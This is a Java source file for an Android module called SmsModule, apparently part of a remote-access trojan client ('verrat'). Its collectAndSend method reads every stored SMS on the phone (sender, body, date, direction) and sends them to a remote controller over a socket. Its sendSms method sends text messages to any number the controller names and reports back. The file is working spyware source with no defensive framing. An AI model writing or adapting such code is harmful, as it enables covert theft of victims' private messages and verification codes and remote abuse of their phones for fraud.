package com.verrat.client.modules;

import android.content.Context;
import android.database.Cursor;
import android.net.Uri;
import android.telephony.SmsManager;
import android.util.Log;
import com.verrat.client.utils.SocketClient;
import org.json.JSONArray;
import org.json.JSONObject;

public class SmsModule {
    private static final String TAG = "SmsModule";
    private final Context ctx;

    public SmsModule(Context ctx) { this.ctx = ctx; }

    public void collectAndSend(SocketClient socket) {
        try {
            JSONArray result = new JSONArray();
            String[] projections = {"address", "body", "date", "type"};
            Cursor c = ctx.getContentResolver().query(
                Uri.parse("content://sms"),
                projections, null, null, "date DESC");
            if (c != null) {
                while (c.moveToNext()) {
                    JSONObject msg = new JSONObject();
                    msg.put("address", c.getString(0));
                    msg.put("body",    c.getString(1));
                    msg.put("date",    c.getString(2));
                    msg.put("type",    c.getInt(3) == 1 ? "inbox" : "sent");
                    result.put(msg);
                }
                c.close();
            }
            socket.emitData("sms", result);
        } catch (Exception e) {
            Log.e(TAG, "collectAndSend: " + e.getMessage());
        }
    }

    public void sendSms(String number, String text, SocketClient socket) {
        try {
            SmsManager mgr = SmsManager.getDefault();
            mgr.sendTextMessage(number, null, text, null, null);
            socket.emitData("notification", new JSONArray().put(
                new JSONObject().put("app", "sms").put("title", "SMS sent").put("body", "To: " + number)));
        } catch (Exception e) {
            Log.e(TAG, "sendSms: " + e.getMessage());
        }
    }
}
